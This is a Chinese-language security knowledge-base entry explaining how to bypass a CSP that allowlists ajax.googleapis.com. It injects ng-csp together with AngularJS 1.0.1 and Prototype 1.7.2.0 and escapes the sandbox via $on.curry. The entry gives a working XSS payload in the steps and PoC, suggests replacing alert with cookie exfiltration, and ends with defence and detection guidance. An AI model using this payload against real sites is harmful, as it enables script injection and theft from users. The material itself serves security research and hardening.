---
id: web-generic-xss-csp-allowlist-googleapis-angularjs-ng-csp-prototype-curry
title: CSP script-src 白名单放行 ajax.googleapis.com 且无 unsafe-eval：ng-app ng-csp + AngularJS 1.0.1 + Prototype 1.7.2.0 的 $on.curry 表达式逃逸绕过
type: scenario
domain: web
path: web/generic/xss
technique: csp-allowlist-angularjs-ng-csp-prototype-curry-expression-bypass
tags:
- xss
- csp
- csp-bypass
- angularjs
- prototypejs
- allowlist
- template-injection
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1348
  verified_at: '2026-12-17T06:13:55+08:00'
  notes: 已对照原文全文核对（原文无本地图片）：CSP script-src 白名单 ajax.googleapis.com 且无 unsafe-eval、payload "ng-app ng-csp> + angularjs/1.0.1/angular.js + prototype/1.7.2.0/prototype.js + {{$on.curry.call().alert(...)}}<!-- 与原文逐字一致；与 web-generic-xss-csp-allowlist-cdn-angularjs-template-injection 对比：该卡要求 unsafe-eval 且用 constructor.constructor/AngularJS 1.0.8，本卡为 ng-csp 解释器模式无 unsafe-eval 的 $on.curry 逃逸，触发条件与库不同，dedup_review 理由成立，非同一链；原文未写 CVE 与版本。
url: /docs/web/generic/xss/web-generic-xss-csp-allowlist-googleapis-angularjs-ng-csp-prototype-curry/
draft: false
kb_aliases:
- ng-csp 绕过 CSP
- AngularJS 1.0.1 Prototype CSP bypass
- $on.curry CSP bypass
- ajax.googleapis.com CSP 绕过
- 无 unsafe-eval 的 AngularJS 模板注入
- ng-app ng-csp
---

## 一句话结论

当页面 CSP 的 `script-src` 白名单放行了 `https://ajax.googleapis.com`（或托管 AngularJS/Prototype 的同类 Google CDN）且**没有 `'unsafe-eval'`、也没有 nonce/hash** 时，攻击者只要有 HTML 注入点，即可从白名单域名加载 `angularjs/1.0.1/angular.js` 与 `prototype/1.7.2.0/prototype.js`，注入带 `ng-app ng-csp` 属性的元素与表达式 `{{$on.curry.call().alert(...)}}`：`ng-csp` 让 AngularJS 走不用 eval 的解释器模式适配严格 CSP，Prototype.js 的 `Function.prototype.curry` 等扩展又让 1.0.1 的表达式沙箱被 `$on.curry.call()` 逃逸，从而在无 unsafe-eval 下执行任意 JS。

## 原理

- **CSP 信任的是来源**：`script-src` 白名单里的 `https://ajax.googleapis.com` 允许加载该域上任意脚本；旧版 AngularJS/Prototype 本身就成了脚本执行原语。
- **为什么需要 ng-csp**：AngularJS 默认用 `new Function`/eval 编译 `{{ }}` 表达式，会被无 `'unsafe-eval'` 的 CSP 拦下；`ng-csp`（no-unsafe-eval）指令让 AngularJS 切换到 CSP 兼容模式，改用内置解释器求值表达式，因此在严格 CSP 下模板仍然生效。
- **表达式沙箱逃逸**：AngularJS 1.0.1 的表达式求值带沙箱（限制访问 window/document/constructor 等）。Prototype.js 1.7.2.0 给 `Function.prototype` 等内置原型增加了 `curry` 等方法，与 Angular 1.0.1 沙箱检查相互作用的已知 payload 为 `{{$on.curry.call().alert('...')}}`——`$on` 是 Angular scope 上的方法，经 Prototype 的 curry 包装与 `.call()` 调用后逃出表达式限制并能调用 `alert` 等任意 JS；此组合即公开的 CSP 白名单绕过用例（原文注：攻击者须在只白名单 `ajax.googleapis.com` 的页面上实现 XSS，与文中引用挑战场景一致）。
- **注入形态**：payload 通常从一个属性值/文本注入点开始（原文为闭合 `href="` 的 `"`），用 `ng-app ng-csp` 挂在元素上、`<script src=...>` 从白名单加载两个库、再用 `{{...}}` 表达式和 `<!--` 注释掉注入点尾部：
  `"ng-app ng-csp><script src=https://ajax.googleapis.com/ajax/libs/angularjs/1.0.1/angular.js></script><script src=https://ajax.googleapis.com/ajax/libs/prototype/1.7.2.0/prototype.js></script>{{$on.curry.call().alert('...')}}<!--`
- **边界**：若 CSP 无第三方白名单域（仅 `'self'`）、有 nonce/hash + strict-dynamic、或不允许注入 `<script src>` 标签（如注入点已 HTML 编码尖括号/引号），该绕过不成立；AngularJS 从 CDN 移除 1.0.1 或为较新版本时也需另找 gadget。

## 触发条件

- 目标页面 CSP：`script-src` 包含 `https://ajax.googleapis.com`（或托管 Prototype/AngularJS 旧版的允许域），且不含 `'unsafe-eval'`（无 unsafe-eval 正是本绕过相对 constructor.constructor 路线的适用点）。
- 存在能把 HTML 标签/属性注入响应的点（反射或存储），且 `<script src=白名单域>` 可插入。
- 浏览器按 CSP 来源加载白名单脚本，未用 nonce/hash 把来源收窄到具体脚本或加 SRI。
- 白名单域上对应旧版本资源仍可访问（angularjs/1.0.1/angular.js、prototype/1.7.2.0/prototype.js）。

## 利用步骤

1. 读响应头确认 CSP：`script-src` 是否有 `https://ajax.googleapis.com` 等允许域、是否无 `'unsafe-eval'`。
2. 确认注入点上下文（能闭合属性/标签并插入 HTML）。
3. 注入 payload（按注入点调整开头闭合方式）：
   `"ng-app ng-csp><script src=https://ajax.googleapis.com/ajax/libs/angularjs/1.0.1/angular.js></script><script src=https://ajax.googleapis.com/ajax/libs/prototype/1.7.2.0/prototype.js></script>{{$on.curry.call().alert('XSS')}}<!--`
4. 页面从白名单域加载两库，AngularJS 以 `ng-csp` 解释器模式求值 `{{ }}`，`$on.curry.call()` 逃逸沙箱执行 `alert` 弹窗。
5. 将 `alert('XSS')` 换成读取/外带数据的 JS（如 `document.cookie` 外带、fetch 回传）验证真实影响；按页面 CSP 的 `connect-src`/`img-src` 等选择外带通道。

## PoC

```html
<!-- 目标 CSP 示例：script-src 'self' https://www.google-analytics.com https://apis.google.com https://ajax.googleapis.com（无 unsafe-eval） -->
<!-- 注入点：<a href="这里"> 属性值，payload： -->
"ng-app ng-csp><script src=https://ajax.googleapis.com/ajax/libs/angularjs/1.0.1/angular.js></script><script src=https://ajax.googleapis.com/ajax/libs/prototype/1.7.2.0/prototype.js></script>{{$on.curry.call().alert('XSS in Video Downloader for Chrome by mandatory')}}<!--
```

原文在 Chrome 视频下载扩展（CSP 白名单 `https://ajax.googleapis.com`，无 unsafe-eval）中实际用该 payload 弹窗（原文称点击扩展图标时触发；配套扩展链见 [[web-generic-xss-chrome-extension-popup-dom-injection-csp-bypass-uxss]]）。未独立复测。

## 变体与关联

- 关联：[[web-generic-xss-csp-allowlist-cdn-angularjs-template-injection]]（白名单 CDN + AngularJS 模板注入，但需要 `'unsafe-eval'` 且用 `constructor.constructor`；本卡是**无 unsafe-eval** 的 ng-csp + Prototype `$on.curry` 变体，触发条件不同）。
- 关联：[[web-generic-xss-angularjs-sandbox-escape]]（`constructor.constructor` / charAt 覆写沙箱逃逸基础卡）。
- 关联：其他白名单域 gadget 卡：[[web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget]]、[[web-generic-xss-csp-allowlist-google-oauth-revoke-jsonp-callback]]、[[web-generic-xss-csp-allowlist-twimg-jsonp-callback-slash-prefix-bypass]]。
- 变体：白名单域为 `apis.google.com` 等其他托管旧库的域时，可换对应旧版库 gadget；`ng-csp` 也可写作 `ng-csp=""`。

## 检测与防御

- 防御：CSP 不要放行经管 CDN 整域（`ajax.googleapis.com` 等），改用 nonce/hash + `'strict-dynamic'` 或精确脚本 URL + SRI；去掉不必要的第三方 script 来源。
- 防御：对输出做上下文编码，禁止注入标签；升级 AngularJS（已 EOL）；不要依赖 CDN 上旧版库。
- 检测：响应/日志中出现 `ng-app ng-csp`、`ajax.googleapis.com/ajax/libs/angularjs/1.0.1`、`prototype/1.7.2.0`、`$on.curry` 等特征；CSP 违规报告；页面加载旧版库的异常请求。
